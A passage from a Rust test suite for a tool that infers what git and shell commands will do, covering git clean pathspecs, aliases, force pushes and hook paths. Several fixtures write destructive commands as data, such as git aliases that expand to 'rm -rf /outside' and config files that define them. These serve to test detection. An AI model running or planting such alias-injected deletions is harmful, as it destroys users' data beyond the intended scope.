        .expect("clean request");
    assert_eq!(
        request.request_assurance,
        effinterp_proto::RequestAssurance::Exact
    );
    assert_eq!(
        request.attributes.get("selection_complete"),
        Some(&AttrValue::Bool(true))
    );
    assert_eq!(
        request.attributes.get("untracked"),
        Some(&AttrValue::Bool(true))
    );
    assert_eq!(
        request.attributes.get("discard_mode"),
        Some(&AttrValue::String("clean".into()))
    );
    assert_eq!(
        request.attributes.get("dry_run"),
        Some(&AttrValue::Bool(false))
    );
    assert_eq!(
        attr(&plan, "git.worktree_discard", "directories"),
        Some(AttrValue::Bool(true))
    );
    let root = analyze(&["git", "clean", "-f", ":/"], Some("/w"));
    assert_eq!(
        attr(&root, "git.clean_request", "selections"),
        Some(strings(&["/w"]))
    );
    // Git discovers the top `:/` names upward from /w; the host resolves it.
    assert_eq!(
        attr(&root, "git.clean_request", "selects_top"),
        Some(AttrValue::Bool(true))
    );
    assert!(!has_boundary(&root, "unrecognized_arguments"));
    let named = analyze(
        &["git", "--work-tree=/w", "clean", "-f", ":/"],
        Some("/w/src"),
    );
    assert_eq!(
        attr(&named, "git.clean_request", "selections"),
        Some(strings(&["/w"]))
    );
    assert_eq!(attr(&named, "git.clean_request", "selects_top"), None);
    // A positive top-relative pathspec beside `:/` is part of the whole tree;
    // an exclusion narrows it, so the selection is no longer known.
    let subset = analyze(&["git", "clean", "-f", ":/", ":/src"], Some("/w"));
    assert_eq!(
        attr(&subset, "git.clean_request", "selects_top"),
        Some(AttrValue::Bool(true))
    );
    for pathspec in [":!build", ":/!build"] {
        let excluded = analyze(&["git", "clean", "-f", ":/", pathspec], Some("/w"));
        assert_eq!(
            attr(&excluded, "git.clean_request", "selects_top"),
            None,
            "{pathspec}"
        );
    }
    // `:(top)` is the long-magic spelling of `:/`; with a path it names
    // only that path, and further magic is not a whole-tree selection.
    for (pathspecs, selects_top) in [
        (&[":(top)"][..], Some(AttrValue::Bool(true))),
        (&[":(top)", ":(top)src"], Some(AttrValue::Bool(true))),
        (&[":(top)build"], None),
        (&[":(top)", ":(exclude)build"], None),
        (&[":(top,exclude)build"], None),
    ] {
        let argv = [&["git", "clean", "-f"][..], pathspecs].concat();
        let plan = analyze(&argv, Some("/w/src"));
        assert_eq!(
            attr(&plan, "git.clean_request", "selects_top"),
            selects_top,
            "{pathspecs:?}"
        );
    }
    let plan = Engine::new()
        .analyze(&Subject::Exec {
            argv: ["git", "clean", "-fd"]
                .into_iter()
                .map(str::to_string)
                .collect(),
            cwd: Some("/w".into()),
            context: HostContext {
                env: std::collections::BTreeMap::from([
                    ("GIT_WORK_TREE".into(), "/alternate".into()),
                    ("GIT_DIR".into(), "/alternate/.git".into()),
                ]),
                ..HostContext::default()
            },
        })
        .unwrap();
    let request = plan
        .effects
        .iter()
        .find(|effect| effect.operation.0 == "git.clean_request")
        .expect("environment-configured clean request");
    assert_eq!(
        request.attributes.get("root_uses_invocation_cwd"),
        Some(&AttrValue::Bool(false))
    );
    // A -C naming the invocation's own directory still discovers from it.
    // Any -C alone discovers from the worktree it names; a named work tree
    // does not discover at all.
    for (argv, from_cwd, from_worktree) in [
        (&["git", "-C", ".", "clean", "-fd"][..], true, true),
        (&["git", "-C", "/w/src", "clean", "-fd"], true, true),
        (&["git", "-C", "..", "clean", "-fd"], false, true),
        (&["git", "-C", "other", "clean", "-fd"], false, true),
        (&["git", "--work-tree=/w/src", "clean", "-fd"], false, false),
    ] {
        let plan = analyze(argv, Some("/w/src"));
        let request = plan
            .effects
            .iter()
            .find(|effect| effect.operation.0 == "git.clean_request")
            .unwrap();
        assert_eq!(
            request.attributes.get("root_uses_invocation_cwd"),
            Some(&AttrValue::Bool(from_cwd)),
            "{argv:?}"
        );
        assert_eq!(
            request.attributes.get("discovers_from_worktree"),
            Some(&AttrValue::Bool(from_worktree)),
            "{argv:?}"
        );
    }

    for source in [
        r#"GIT_WORK_TREE="$UNKNOWN" git clean -fd"#,
        r#"GIT_WORK_TREE="$UNKNOWN" git -C /repo restore ./file"#,
    ] {
        let plan = Engine::new()
            .analyze(&Subject::Shell {
                source: source.into(),
                cwd: Some("/w".into()),
                context: Default::default(),
            })
            .unwrap();
        validate_plan(&plan).unwrap();
        assert!(
            !plan.effects.iter().any(|effect| matches!(
                effect.operation.0.as_str(),
                "git.clean_request" | "git.worktree_discard_request"
            )),
            "{source}"
        );
    }
    let plan = Engine::new()
        .analyze(&Subject::Shell {
            source: r#"GIT_DIR="$UNKNOWN" git status"#.into(),
            cwd: Some("/w".into()),
            context: Default::default(),
        })
        .unwrap();
    validate_plan(&plan).unwrap();
    assert!(plan.effects.iter().any(|effect| matches!(&effect.resource,
        ResourceExpr::Concrete { identity: ResourceIdentity::GitRepository { git_dir: Some(dir), .. } }
        if matches!(dir.as_ref(), ResourceExpr::Unresolved { family } if family.0 == "filesystem"))));
    let plan = Engine::new()
        .analyze(&Subject::Shell {
            source: "GIT_WORK_TREE=tree GIT_DIR=metadata git -C /repo restore ./file".into(),
            cwd: Some("/w".into()),
            context: Default::default(),
        })
        .unwrap();
    validate_plan(&plan).unwrap();
    let request = plan
        .effects
        .iter()
        .find(|effect| effect.operation.0 == "git.worktree_discard_request")
        .unwrap();
    assert_eq!(
        request.attributes.get("selections"),
        Some(&strings(&["/repo/tree/file"]))
    );
    assert_eq!(
        request.attributes.get("root_uses_invocation_cwd"),
        Some(&AttrValue::Bool(false))
    );
    assert!(matches!(&request.resource,
        ResourceExpr::Concrete { identity: ResourceIdentity::GitRepository { git_dir: Some(dir), .. } }
        if display_resource(dir) == "fs:/repo/metadata"));

    let plan = analyze(&["git", "clean"], Some("/w"));
    assert!(has_effect(&plan, "git.read", "/w"));
    assert!(
        !plan
            .effects
            .iter()
            .any(|effect| effect.operation.0 == "git.clean_request")
    );

    let plan = analyze(
        &["git", "-c", "clean.requireForce=false", "clean"],
        Some("/w"),
    );
    assert!(has_effect(&plan, "git.worktree_discard", "/w"));

    let plan = analyze(
        &[
            "git",
            "-c",
            "clean.requireForce=false",
            "-c",
            "clean.requireForce=true",
            "clean",
        ],
        Some("/w"),
    );
    assert!(has_effect(&plan, "git.read", "/w"));
    for args in [
        vec!["-nf"],
        vec!["-fn"],
        vec!["-if"],
        vec!["-f", "--no-force"],
        vec!["--", "-f"],
        vec!["-e", "-f"],
    ] {
        let mut argv = vec!["git", "clean"];
        argv.extend(args);
        let plan = analyze(&argv, Some("/w"));
        assert!(
            !plan
                .effects
                .iter()
                .any(|e| e.operation.0 == "git.worktree_discard"),
            "{argv:?}"
        );
        if argv.contains(&"-if") {
            assert!(
                plan.boundaries.iter().any(|boundary| {
                    boundary.reason.as_str() == "model_coverage"
                        && boundary
                            .detail
                            .as_deref()
                            .is_some_and(|detail| detail.contains("--interactive"))
                }),
                "{argv:?}"
            );
        }
    }
    // An unmodeled switch keeps the known force and selection.
    let plan = analyze(&["git", "clean", "-f", "--unknown"], Some("/w"));
    assert_eq!(
        attr(&plan, "git.clean_request", "force"),
        Some(AttrValue::Bool(true))
    );
    assert!(attr(&plan, "process.exec", "argument_rejection").is_some());
    for args in [
        vec!["--no-force", "-f"],
        vec!["-nf", "--no-dry-run"],
        vec!["-if", "--no-interactive"],
    ] {
        let mut argv = vec!["git", "clean"];
        argv.extend(args);
        let plan = analyze(&argv, Some("/w"));
        assert_eq!(
            attr(&plan, "git.worktree_discard", "force"),
            Some(AttrValue::Bool(true))
        );
        assert_eq!(
            attr(&plan, "git.worktree_discard", "dry_run"),
            Some(AttrValue::Bool(false))
        );
    }
    for (cwd, args, paths) in [
        ("/w", vec![], vec!["/w"]),
        ("/w/sub", vec![], vec!["/w/sub"]),
        ("/w", vec!["."], vec!["/w"]),
        ("/w/sub", vec![".."], vec!["/w"]),
        ("/w", vec!["build", "."], vec!["/w/build", "/w"]),
        ("/w", vec!["--", "-n"], vec!["/w/-n"]),
        ("/w", vec![":(top)"], vec!["/w"]),
    ] {
        let mut argv = vec!["git", "clean", "-f"];
        argv.extend(args);
        let plan = analyze(&argv, Some(cwd));
        let effects: Vec<_> = plan
            .effects
            .iter()
            .filter(|e| e.operation.0 == "git.worktree_discard")
            .collect();
        assert_eq!(effects.len(), paths.len(), "{argv:?}");
        for (effect, path) in effects.iter().zip(paths) {
            assert_eq!(
                effect.attributes.get("selection_path"),
                Some(&AttrValue::String(path.into())),
                "{argv:?}"
            );
            assert!(!effect.attributes.contains_key("whole_worktree"));
        }
    }
    for (args, cwd) in [(vec!["*"], Some("/w")), (vec![], None)] {
        let mut argv = vec!["git", "clean", "-f"];
        argv.extend(args);
        let plan = analyze(&argv, cwd);
        assert_eq!(
            attr(&plan, "git.worktree_discard", "selection_path"),
            None,
            "{argv:?}"
        );
        assert!(has_boundary(&plan, "unrecognized_arguments"), "{argv:?}");
    }

    // An exclude pattern only removes files from the set inside the pathspec,
    // so the discard stays exactly the pathspec the command named.
    let plan = analyze(&["git", "clean", "-f", "-e", "keep", "."], Some("/w"));
    assert_eq!(
        attr(&plan, "git.worktree_discard", "selection_path"),
        Some(AttrValue::String("/w".into()))
    );
    assert_eq!(
        attr(&plan, "git.clean_request", "excluded"),
        Some(AttrValue::Bool(true))
    );
    assert!(!has_boundary(&plan, "unrecognized_arguments"));
}

#[test]
fn git_aliases_preserve_quoting_shell_effects_and_forwarded_arguments() {
    let plan = analyze(
        &["git", "-c", "alias.wipe=reset --hard", "wipe"],
        Some("/w"),
    );
    assert!(!has_boundary(&plan, "unresolved_alias"));
    assert!(has_effect(&plan, "git.worktree_discard", "/w"));
    assert_eq!(
        plan.coverage.0[&Domain::new("git")].level,
        CoverageLevel::Full
    );

    // git never lets an alias shadow a command it already has.
    let builtin = analyze(
        &["git", "-c", "alias.status=reset --hard", "status"],
        Some("/w"),
    );
    assert!(
        !builtin
            .effects
            .iter()
            .any(|effect| effect.operation.0 == "git.worktree_discard")
    );
    assert!(has_effect(&builtin, "git.read", "/w"));

    for expansion in [
        "alias.wipe=reset '--hard'",
        "alias.wipe=reset \"--hard\"",
        "alias.wipe=reset --h\\ard",
        "alias.wipe=reset --hard \"$REV\"",
    ] {
        let plan = analyze(&["git", "-c", expansion, "wipe"], Some("/w"));
        assert!(!has_boundary(&plan, "unresolved_alias"), "{expansion}");
        assert!(
            has_effect(&plan, "git.worktree_discard", "/w"),
            "{expansion}"
        );
    }
    for (expansion, path) in [
        ("alias.wipe=restore 'two words'", "two words"),
        ("alias.wipe=restore \"two words\"", "two words"),
        ("alias.wipe=restore two\\ words", "two words"),
        ("alias.wipe=restore '$HOME;file'", "$HOME;file"),
        ("alias.wipe=restore \"a\\qb\"", "aqb"),
    ] {
        let plan = analyze(&["git", "-c", expansion, "wipe"], Some("/w"));
        assert_eq!(
            attr(&plan, "git.worktree_discard_request", "selections"),
            Some(strings(&[&format!("/w/{path}")])),
            "{expansion}"
        );
    }
    for expansion in ["alias.wipe=reset '--hard", "alias.wipe=reset --hard\\"] {
        let plan = analyze(&["git", "-c", expansion, "wipe"], Some("/w"));
        assert!(has_boundary(&plan, "unresolved_alias"), "{expansion}");
        assert!(has_effect(&plan, "git.worktree_discard", "/w"));
        assert!(attr(&plan, "process.exec", "argument_rejection").is_some());
    }
    for argv in [
        vec!["git", "-c", "alias.wipe=!rm -rf /outside", "wipe"],
        vec!["git", "-c", "alias.wipe=!rm -rf", "wipe", "/outside"],
        vec![
            "git",
            "-c",
            "alias.wipe=!f() { rm -rf \"$1\"; }; f",
            "wipe",
            "/outside",
        ],
    ] {
        let plan = analyze(&argv, Some("/w/subdir"));
        assert!(
            has_effect(&plan, "filesystem.delete", "/outside"),
            "{argv:?}: {:?}",
            ops(&plan)
        );
        assert!(!has_boundary(&plan, "unresolved_alias"));
        let deletion = plan
            .effects
            .iter()
            .find(|effect| effect.operation.0 == "filesystem.delete")
            .unwrap();
        assert!(!deletion.provenance.is_empty());
    }
    let overridden = analyze(
        &[
            "git",
            "-c",
            "alias.wipe=!rm -rf /outside",
            "--config-env=alias.wipe=ALIAS",
            "wipe",
        ],
        Some("/w"),
    );
    assert!(has_boundary(&overridden, "unresolved_alias"));
    assert!(has_effect(&overridden, "filesystem.delete", "/outside"));
    let relative = analyze(
        &["git", "-c", "alias.wipe=!rm -rf relative", "wipe"],
        Some("/w/subdir"),
    );
    assert!(!has_effect(
        &relative,
        "filesystem.delete",
        "/w/subdir/relative"
    ));
}

#[test]
fn git_alias_prefix_retains_repository_and_config_options() {
    for (options, name, path, rejected) in [
        (
            vec!["-c", "alias.stage-fixture=-C child add"],
            "stage-fixture",
            "/w/child",
            true,
        ),
        (
            vec!["-c", "alias.outer=-c alias.inner=add inner"],
            "outer",
            "/w",
            false,
        ),
        (
            vec![
                "-C",
                "child",
                "-c",
                "alias.nested=-C notes --work-tree=./files --git-dir=./git-store add",
            ],
            "nested",
            "/w/child/notes/files",
            true,
        ),
    ] {
        let mut argv = vec!["git"];
        argv.extend(options);
        argv.extend([name, "--", "fixture.txt"]);
        let plan = analyze(&argv, Some("/w"));
        assert!(has_effect(&plan, "git.index_write", path), "{argv:?}");
        assert!(
            has_effect(&plan, "filesystem.read", &format!("{path}/fixture.txt")),
            "{argv:?}"
        );
        assert_eq!(
            attr(&plan, "process.exec", "argument_rejection").is_some(),
            rejected,
            "{argv:?}"
        );
    }
}

#[test]
fn git_alias_section_is_case_insensitive() {
    let plan = analyze(
        &["git", "-c", "ALIAS.WIPE=reset --hard", "WiPe"],
        Some("/w"),
    );
    assert!(!has_boundary(&plan, "unresolved_alias"));
    assert!(!has_boundary(&plan, "unmodeled_subcommand"));
    assert_eq!(
        attr(&plan, "git.reset_request", "reset_mode"),
        Some(AttrValue::String("hard".into()))
    );
}

#[test]
fn git_observed_repository_aliases_keep_config_provenance_and_refuse_unresolved_layers() {
    use effinterp_engine::{
        SourceRefusal, SourceRequest, SourceResolver, SourceResponse, UnavailableReason,
    };
    struct Config(&'static str);
    impl SourceResolver for Config {
        fn resolve(&self, request: SourceRequest<'_>) -> SourceResponse {
            if request.path == "/w/subdir/.git/HEAD" && self.0.starts_with("# nested repository") {
                SourceResponse::Source(b"ref: refs/heads/main\n".to_vec())
            } else if request.path == "/w/.git/config" {
                SourceResponse::Source(self.0.as_bytes().to_vec())
            } else {
                SourceResponse::Refused(SourceRefusal::Unavailable(UnavailableReason::Missing))
            }
        }
        fn siblings(&self, _: &str) -> Option<Vec<String>> {
            None
        }
    }
    for config in [
        "[alias]\n wipe = !rm -rf /outside\n",
        "[alias]\n wipe = \"!rm -rf /outside\" # comment\n",
        "[alias]\n wipe = !rm \\\n-rf /outside\n",
    ] {
        for env in [
            BTreeMap::new(),
            BTreeMap::from([
                ("GIT_CONFIG_COUNT".into(), "1".into()),
                ("GIT_CONFIG_KEY_0".into(), "user.name".into()),
                ("GIT_CONFIG_VALUE_0".into(), "Fixture User".into()),
            ]),
            BTreeMap::from([("GIT_CONFIG_PARAMETERS".into(), "'color.ui'='never'".into())]),
        ] {
            let plan = Engine::new()
                .with_resolver(Box::new(Config(config)))
                .analyze(&Subject::Exec {
                    argv: vec!["git".into(), "wipe".into()],
                    cwd: Some("/w/subdir".into()),
                    context: HostContext {
                        env,
                        ..Default::default()
                    },
                })
                .unwrap();
            validate_plan(&plan).unwrap();
            assert!(
                has_effect(&plan, "filesystem.delete", "/outside"),
                "{config}: {:?}",
                ops(&plan)
            );
            assert!(plan.provenance.iter().any(|node| matches!(&node.kind, ProvenanceKind::SourceInput { path, .. } if path == "/w/.git/config")));
        }
    }
    for config in [
        "[alias]\n wipe = !rm -rf /outside\n[include]\n path = other\n",
        "[alias]\n wipe = !rm -rf /outside\n[extensions]\n worktreeConfig = true\n",
        "[alias]\n wipe = \"!rm -rf /outside\n",
        "# nested repository\n[alias]\n wipe = !rm -rf /outside\n",
        "[broken!]\n x = y\n[alias]\n wipe = !rm -rf /outside\n",
        "[core]\n 1invalid = true\n[alias]\n wipe = !rm -rf /outside\n",
    ] {
        let plan = Engine::new()
            .with_resolver(Box::new(Config(config)))
            .analyze(&Subject::Exec {
                argv: vec!["git".into(), "wipe".into()],
                cwd: Some("/w/subdir".into()),
                context: Default::default(),
            })
            .unwrap();
        assert!(has_boundary(&plan, "unresolved_alias"), "{config}");
        assert!(
            !plan
                .effects
                .iter()
                .any(|effect| effect.operation.0 == "filesystem.delete")
        );
    }
}

#[test]
fn git_push_force() {
    let plan = analyze(&["git", "push", "--force", "origin", "main"], Some("/w"));
    assert!(has_effect(&plan, "git.remote_sync", "/w"));
    assert!(
        plan.effects
            .iter()
            .any(|effect| effect.operation.0 == "process.exec")
    );
    assert!(
        !plan
            .effects
            .iter()
            .any(|effect| effect.operation.0 == "network.connect")
    );
    assert_eq!(
        attr(&plan, "git.remote_sync", "force"),
        Some(AttrValue::Bool(true))
    );
    assert!(has_effect(&plan, "network.upload", "?network"));
    assert!(has_boundary(&plan, "unmodeled_hooks"));

    // `--fo` is ambiguous between --force and --force-with-lease and
    // selects neither.
    let plan = analyze(&["git", "push", "--fo", "origin", "main"], Some("/w"));
    assert_eq!(
        attr(&plan, "git.remote_sync", "force"),
        Some(AttrValue::Bool(false))
    );
}

// The per-destination lists either enumerate every destination or stay absent,
// so a push guard over them reads an unknown push as unknown, never as a push
// that misses `main`. The `known_` witness lists name only destinations known
// to match, whatever the rest of the push is.
#[test]
fn git_push_destination_lists_are_complete_or_absent() {
    let names = |names: &[&str]| {
        Some(AttrValue::List(
            names
                .iter()
                .map(|name| AttrValue::String((*name).into()))
                .collect(),
        ))
    };
    let request = |source: &str| {
        let plan = Engine::new()
            .analyze(&Subject::Shell {
                source: source.into(),
                cwd: Some("/w".into()),
                context: Default::default(),
            })
            .unwrap();
        plan.effects
            .into_iter()
            .find(|effect| effect.operation.0 == "git.push_request")
            .unwrap_or_else(|| panic!("missing push request for {source}"))
            .attributes
    };
    let lists = |source: &str| {
        let request = request(source);
        [
            "updated_destinations",
            "deleted_destinations",
            "leased_destinations",
            "unleased_forced_destinations",
            "known_deleted_destinations",
            "known_unleased_forced_destinations",
        ]
        .map(|key| request.get(key).cloned())
    };
    let none = names(&[]);
    for source in [
        "git push",
        "git push origin",
        "git push --all origin",
        "git push --mirror origin",
        "git push origin main --tags",
        "git push origin main --follow-tags",
        "git push --prune origin main",
        r#"git push origin "$(cat f)""#,
        "git push origin :",
        // A symbolic lease value may cover `main`.
        r#"git push --force-with-lease="$(cat f)" origin +main"#,
    ] {
        assert_eq!(
            lists(source),
            [None, None, None, None, none.clone(), none.clone()],
            "{source}"
        );
    }
    for source in [
        r#"git push origin +main "$(cat f)""#,
        "git push origin +main --tags",
        "git push --prune origin +main",
    ] {
        assert_eq!(
            lists(source),
            [None, None, None, None, none.clone(), names(&["main"])],
            "{source}"
        );
    }
    // `HEAD` and `@` name the current branch, which the model does not know:
    // a list that would select it is left out, one that selects nothing is
    // known empty.
    for source in [
        "git push origin HEAD",
        "git push origin @",
        "git push origin main:HEAD",
    ] {
        assert_eq!(
            lists(source),
            [
                None,
                none.clone(),
                none.clone(),
                none.clone(),
                none.clone(),
                none.clone()
            ],
            "{source}"
        );
    }
    // The witnesses keep `HEAD` and `@` as spelled: a force or deletion is
    // known even where the branch name is not.
    for (source, head) in [
        ("git push origin +HEAD", "HEAD"),
        ("git push origin +@", "@"),
        ("git push origin +main:HEAD", "HEAD"),
    ] {
        assert_eq!(
            lists(source),
            [
                None,
                none.clone(),
                none.clone(),
                None,
                none.clone(),
                names(&[head])
            ],
            "{source}"
        );
    }
    // A forced matching push names no branch, yet its force is known.
    assert_eq!(
        lists("git push origin +:"),
        [None, None, None, None, none.clone(), names(&[""])]
    );
    assert_eq!(
        lists("git push origin :HEAD"),
        [
            none.clone(),
            None,
            none.clone(),
            none.clone(),
            names(&["HEAD"]),
            none.clone()
        ]
    );
    // A certain configured forced refspec is a witness; an unestablished
    // one only makes the push possibly unleased forced.
    let configured = "git -c remote.origin.push=+refs/heads/main:refs/heads/main push origin";
    assert_eq!(lists(configured)[5], names(&["main"]), "{configured}");
    // Where the lease is unknown, a named lease is compared with the
    // destination's spelling, as the push guards have compared it: for
    // `HEAD`, and for a target no ref name can spell.
    for (source, possible) in [
        (configured, false),
        (
            "git config remote.origin.push '+refs/heads/*:refs/heads/*' && git push origin",
            true,
        ),
        ("git push origin main", false),
        ("git push --force-with-lease=main origin +HEAD", true),
        ("git push --force-with-lease=HEAD origin +HEAD", false),
        ("git push --force-with-lease='ma*' origin +main", true),
    ] {
        assert_eq!(
            request(source).get("possibly_unleased_forced"),
            Some(&AttrValue::Bool(possible)),
            "{source}"
        );
    }
    // Beside `HEAD` the complete lists are left out, yet the witnesses still
    // name a protected branch known to be updated and leased.
    let head = request("git push --force-with-lease=main origin +main HEAD");
    assert_eq!(
        head.get("known_updated_destinations").cloned(),
        names(&["main", "HEAD"])
    );
    assert_eq!(
        head.get("known_leased_destinations").cloned(),
        names(&["main"])
    );
    assert_eq!(head.get("leased_destinations"), None);
    // A literal target spelling the destination proves its lease beside an
    // unreadable one.
    for source in [
        r#"L=; git push --force-with-lease="$L" --force-with-lease=main origin +main"#,
        "git push --force-with-lease='ma*' --force-with-lease=main origin +main",
    ] {
        assert_eq!(
            lists(source),
            [
                names(&["main"]),
                none.clone(),
                names(&["main"]),
                none.clone(),
                none.clone(),
                none.clone()
            ],
            "{source}"
        );
    }
    assert_eq!(
        lists(r#"git push origin :main "$(cat f)""#),
        [None, None, None, None, names(&["main"]), none.clone()]
    );
    assert_eq!(
        lists("git push origin :main feature"),
        [
            names(&["feature"]),
            names(&["main"]),
            none.clone(),
            none.clone(),
            names(&["main"]),
            none.clone(),
        ]
    );
    assert_eq!(
        lists("git push --force-with-lease=main origin +main +topic"),
        [
            names(&["main", "topic"]),
            none.clone(),
            names(&["main"]),
            names(&["topic"]),
            none.clone(),
            names(&["topic"]),
        ]
    );
    // A lease is never consulted for a deletion.
    assert_eq!(
        lists("git push --force-with-lease=master origin main :master"),
        [
            names(&["main"]),
            names(&["master"]),
            none.clone(),
            none.clone(),
            names(&["master"]),
            none.clone(),
        ]
    );
    assert_eq!(
        lists("gh api -X PATCH repos/o/r/git/refs/heads/main -F force=true -f sha=abc"),
        [
            names(&["main"]),
            none.clone(),
            none.clone(),
            names(&["main"]),
            none.clone(),
            names(&["main"]),
        ]
    );
}

#[test]
fn git_push_request_certifies_literal_controls_without_remote_fabrication() {
    for argv in [
        vec!["git", "push", "--force", "origin", "main"],
        vec!["git", "push", "--force-with-lease=main", "origin", "main"],
        vec!["git", "push", "--delete", "origin", "old"],
        vec!["git", "push", "origin", "tag", "main"],
        vec!["git", "push", "--force", "--no-force", "origin", "main"],
        vec!["git", "push", "--force"],
    ] {
        let plan = analyze(&argv, Some("/w"));
        let request = plan
            .effects
            .iter()
            .find(|effect| effect.operation.0 == "git.push_request")
            .unwrap_or_else(|| panic!("missing push request for {argv:?}"));
        assert_eq!(
            request.request_assurance,
            effinterp_proto::RequestAssurance::Exact,
            "{argv:?}"
        );
        assert_eq!(
            request.modality,
            effinterp_proto::Modality::MustOnSuccess,
            "{argv:?}"
        );
    }
    let prune = analyze(&["git", "push", "--prune", "origin"], Some("/w"));
    let deletion = prune
        .effects
        .iter()
        .find(|effect| effect.operation.0 == "git.ref_delete_request")
        .expect("push prune deletion request");
    assert_eq!(
        deletion.request_assurance,
        effinterp_proto::RequestAssurance::Exact
    );
    assert_eq!(
        deletion.attributes.get("remote"),
        Some(&AttrValue::String("origin".into()))
    );
    assert_eq!(
        deletion.attributes.get("prune"),
        Some(&AttrValue::Bool(true))
    );
    for argv in [
        ["git", "push", "origin"].as_slice(),
        ["git", "push", "--dry-run", "--prune", "origin"].as_slice(),
    ] {
        let plan = analyze(argv, Some("/w"));
        assert!(
            !plan
                .effects
                .iter()
                .any(|effect| effect.operation.0 == "git.ref_delete_request"),
            "{argv:?}"
        );
    }
    for source in [
        "git push --dry-run",
        "git push --dry-run -- \"$REMOTE\" main",
        "git push --dry-run \"$REMOTE\" main",
        "git push --dry-run --repo=\"$REMOTE\"",
    ] {
        let plan = Engine::new()
            .analyze(&Subject::Shell {
                source: source.into(),
                cwd: Some("/w".into()),
                context: Default::default(),
            })
            .unwrap();
        assert_eq!(attr(&plan, "git.remote_sync", "remote"), None, "{source}");
        assert_eq!(
            attr(&plan, "git.remote_sync", "remote_complete"),
            Some(AttrValue::Bool(false)),
            "{source}"
        );
        assert!(
            !plan
                .effects
                .iter()
                .any(|effect| effect.operation.0 == "git.push_request")
        );
    }
    for argv in [
        vec!["git", "push", "origin", "main"],
        vec!["git", "push", "--repo=backup", "main"],
        vec!["git", "push", "--force"],
    ] {
        let plan = analyze(&argv, Some("/w"));
        for key in ["remote", "remote_complete"] {
            assert_eq!(
                attr(&plan, "git.remote_sync", key),
                attr(&plan, "git.push_request", key),
                "{argv:?}: {key}"
            );
        }
    }
    let plan = analyze(&["git", "push", "--force"], Some("/w"));
    let request = plan
        .effects
        .iter()
        .find(|effect| effect.operation.0 == "git.push_request")
        .unwrap();
    assert_eq!(
        request.attributes.get("destination_complete"),
        Some(&AttrValue::Bool(false))
    );
    assert_eq!(request.attributes.get("updated_destinations"), None);
    assert_eq!(
        request.attributes.get("force"),
        Some(&AttrValue::Bool(true))
    );
    assert_eq!(
        request.attributes.get("dry_run"),
        Some(&AttrValue::Bool(false))
    );
    let plan = analyze(&["git", "push", "+main"], Some("/w"));
    let request = plan
        .effects
        .iter()
        .find(|effect| effect.operation.0 == "git.push_request")
        .unwrap();
    assert_eq!(
        request.attributes.get("known_unleased_forced_destinations"),
        Some(&strings(&["main"]))
    );
    let plan = analyze(&["git", "push", "origin", ":old"], Some("/w"));
    let request = plan
        .effects
        .iter()
        .find(|effect| effect.operation.0 == "git.push_request")
        .unwrap();
    assert_eq!(
        request.attributes.get("deleted_destinations"),
        Some(&strings(&["old"]))
    );
    for (key, value) in [("active", true), ("abort", false), ("dry_run", false)] {
        assert_eq!(
            request.attributes.get(key),
            Some(&AttrValue::Bool(value)),
            "{key}"
        );
    }

    for argv in [
        vec!["git", "push", "--dry-run", "origin", "main"],
        vec!["git", "push", "--dry-run", "--force", "origin", "main"],
        vec!["git", "push", "--dry-run", "--mirror", "origin"],
    ] {
        let plan = analyze(&argv, Some("/w"));
        assert!(has_boundary(&plan, "unmodeled_hooks"), "{argv:?}");
        assert_eq!(
            attr(&plan, "git.remote_sync", "remote"),
            Some(AttrValue::String("origin".into()))
        );
        assert_eq!(
            attr(&plan, "git.remote_sync", "remote_complete"),
            Some(AttrValue::Bool(true))
        );
        assert_eq!(
            plan.coverage.level(&Domain::new("process")),
            Some(CoverageLevel::Partial)
        );
        assert!(
            !plan
                .effects
                .iter()
                .any(|effect| effect.operation.0 == "git.push_request")
        );
    }
    for argv in [
        vec!["git", "push", "--dry-run", "origin", "main"],
        vec!["git", "push", "--help", "origin", "main"],
        vec!["git", "push", "--force=maybe", "origin", "main"],
        vec!["git", "push", "--repo"],
        vec!["git", "push", "origin", "main..bad"],
        vec!["git", "push", "origin", "refs/heads/.hidden"],
        vec!["git", "push", "--delete", "--all", "origin"],
        vec!["git", "push", "--mirror", "origin", "main"],
    ] {
        let plan = analyze(&argv, Some("/w"));
        assert!(
            !plan.effects.iter().any(|effect| {
                effect.operation.0 == "git.push_request"
                    && effect.request_assurance == effinterp_proto::RequestAssurance::Exact
            }),
            "uncertified push request for {argv:?}"
        );
    }
    let plan = Engine::new()
        .analyze(&Subject::Shell {
            source: r#"git push -- "$REMOTE" main"#.into(),
            cwd: Some("/w".into()),
            context: Default::default(),
        })
        .unwrap();
    let request = plan
        .effects
        .iter()
        .find(|effect| effect.operation.0 == "git.push_request")
        .unwrap();
    assert_eq!(
        request.request_assurance,
        effinterp_proto::RequestAssurance::Exact
    );
    assert_eq!(
        request.attributes.get("controls_complete"),
        Some(&AttrValue::Bool(true))
    );
    assert_eq!(
        request.attributes.get("remote_complete"),
        Some(&AttrValue::Bool(false))
    );
    assert_eq!(
        request.attributes.get("destination_complete"),
        Some(&AttrValue::Bool(false))
    );
    let plan = Engine::new()
        .analyze(&Subject::Shell {
            source: r#"git push --force "$REMOTE" main"#.into(),
            cwd: Some("/w".into()),
            context: Default::default(),
        })
        .unwrap();
    let request = plan
        .effects
        .iter()
        .find(|effect| effect.operation.0 == "git.push_request")
        .unwrap();
    assert_eq!(
        request.request_assurance,
        effinterp_proto::RequestAssurance::Exact
    );
    assert_eq!(
        request.attributes.get("force"),
        Some(&AttrValue::Bool(true))
    );
    assert_eq!(
        request.attributes.get("controls_complete"),
        Some(&AttrValue::Bool(true))
    );
    assert_eq!(
        request.attributes.get("destination_complete"),
        Some(&AttrValue::Bool(false))
    );
}

#[test]
fn git_config_distinguishes_a_repository_hook_path_from_other_writes() {
    for (command, sets_path) in [
        ("git config CoRe.HooksPath project-hooks", true),
        ("git config set --local core.hooksPath project-hooks", true),
        (
            "git config --replace-all core.hooksPath project-hooks",
            true,
        ),
        ("git config --global core.hooksPath project-hooks", false),
        (
            "git config --file alternate core.hooksPath project-hooks",
            false,
        ),
        ("git config --unset core.hooksPath", false),
        ("git config core.other.hooksPath project-hooks", false),
    ] {
        let plan = Engine::new()
            .analyze(&Subject::Shell {
                source: command.into(),
                cwd: Some("/w".into()),
                context: Default::default(),
            })
            .unwrap();
        assert_eq!(
            attr(&plan, "git.config_write", "config_hooks_path_set") == Some(AttrValue::Bool(true)),
            sets_path,
            "{command}"
        );
    }
}

#[test]
fn git_commit_keeps_unmodeled_hooks() {
    for argv in [
        ["git", "commit", "-m", "x"].as_slice(),
        ["git", "commit", "--no-verify", "-m", "x"].as_slice(),
    ] {
        let plan = analyze(argv, Some("/w"));
        assert!(has_boundary(&plan, "unmodeled_hooks"));
        assert_eq!(
